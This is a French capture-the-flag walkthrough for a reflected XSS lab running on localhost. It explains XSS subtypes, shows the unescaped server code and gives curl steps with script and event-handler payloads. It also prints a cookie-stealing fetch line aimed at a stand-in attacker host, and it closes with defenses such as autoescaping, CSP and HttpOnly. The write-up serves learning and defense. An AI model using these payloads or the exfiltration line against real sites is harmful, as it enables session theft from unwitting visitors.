# Le Tableau d'Annonces — XSS Réfléchie (Facile)

Challenge cible : **http://localhost:5014/**. Aucun compte, aucun bot — tu es ton propre "victime"
sur ce poste.

## Résumé

Une XSS réfléchie se produit quand une application renvoie, dans sa réponse HTML, une donnée
fournie par la requête (paramètre d'URL, champ de formulaire GET...) **sans l'échapper**. Le
script ne vit nulle part sur le serveur : il n'existe que dans le lien que tu construis, et ne
s'exécute que chez quiconque clique dessus (toi y compris, pour comprendre le principe).

## Sous-types

### Réfléchie (ce challenge)
Le payload vit entièrement dans l'URL (ou les paramètres de la requête). Il faut faire cliquer la
victime sur un lien piégé pour que son navigateur l'exécute. Rien n'est stocké côté serveur.

### Stockée (voir "Le Parchemin Partagé" et sa variante Difficile)
Le payload est enregistré côté serveur (un commentaire, un paste, un profil...) et s'exécute pour
**chaque** visiteur qui consulte la page, sans qu'un lien spécial soit nécessaire — plus dangereux
car plus discret et plus large.

### DOM-based (connaissance générale)
Le payload n'est jamais vu par le serveur : du JavaScript côté client lit une donnée dangereuse
(`location.hash`, `document.referrer`...) et l'insère dans le DOM via une fonction dangereuse
(`innerHTML`, `document.write`) sans jamais faire de requête serveur avec le payload complet.

## Comment ça marche ici

Le serveur fait l'équivalent de :

```python
return "<p>Résultat de recherche pour : " + msg + "</p>"
```

`msg` vient directement de `?msg=...` dans l'URL, et n'est **jamais échappé** (pas de
`html.escape()`, pas d'autoescaping de template). Tout ce que tu mets dans `msg` devient du HTML
littéral dans la page.

## 1. Confirmer la réflexion

```bash
curl -s "http://localhost:5014/?msg=bonjour"
```

Le mot "bonjour" apparaît tel quel dans le HTML renvoyé — normal jusqu'ici.

## 2. Casser le contexte HTML

```bash
curl -s "http://localhost:5014/?msg=<b>test</b>"
```

Le `<b>` n'est pas affiché comme texte ("&lt;b&gt;") mais interprété comme une vraie balise HTML
(le mot "test" apparaîtrait en gras dans un navigateur). C'est la preuve que l'échappement
n'existe pas.

## 3. Injecter du JavaScript

```bash
curl -s "http://localhost:5014/?msg=<script>alert(document.domain)</script>"
```

Ouvre cette URL dans un navigateur : une alerte apparaît. En conditions réelles, ce script
exécuterait n'importe quoi avec les privilèges de la page — typiquement, voler le cookie de
session d'un visiteur piégé et l'envoyer vers un serveur contrôlé par l'attaquant :

```html
<script>fetch('http://attaquant.exemple/collect?c=' + document.cookie)</script>
```

(sur ce challenge, le but est juste de prouver l'exécution — pas de voler un vrai cookie, c'est le
rôle du poste "Le Conseil Sous Scellés", qui utilise un vrai bot admin.)

## 4. Un gestionnaire d'événement marche aussi, sans balise `<script>`

Si un filtre bloquait un jour le mot `script` (pas le cas ici), d'autres vecteurs produisent le
même résultat :

```
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
```

Tous ces payloads déclenchent du JavaScript sans jamais écrire le mot "script".

## 5. Pourquoi un lien, et pas juste "exécuter dans sa propre console" ?

La distinction est importante : taper du JavaScript dans la console de son propre navigateur
n'exploite rien — c'est toi qui parles à toi-même. Une XSS réfléchie n'a de valeur offensive que
si elle s'exécute **pour quelqu'un d'autre** : l'attaque réelle consiste à envoyer le lien piégé
(souvent raccourci ou caché dans un bouton "cliquez ici") à une victime, dont le navigateur
exécutera le script avec SES cookies et SA session, pas ceux de l'attaquant.

## Défense

- Échapper systématiquement toute donnée utilisateur avant de l'insérer dans du HTML — dans Flask,
  utiliser `render_template()` avec Jinja2 (autoescaping activé par défaut), jamais de
  concaténation de chaînes brute :

```python
from flask import render_template_string
# Jinja2 échappe automatiquement {{ msg }} -> &lt;script&gt;...
return render_template_string("<p>Résultat : {{ msg }}</p>", msg=msg)
```

- Pour du contenu qui doit rester du HTML riche (rare), utiliser une bibliothèque de
  sanitization dédiée (ex: `bleach` en Python) avec une liste blanche stricte de balises.
- Ajouter un en-tête `Content-Security-Policy` restrictif (`script-src 'self'`) comme filet de
  sécurité supplémentaire — voir le poste "Le Conseil Sous Scellés" pour creuser ce point.
- Cookies de session en `HttpOnly` pour qu'ils restent inaccessibles même si une XSS passe malgré
  tout entre les mailles du filet.
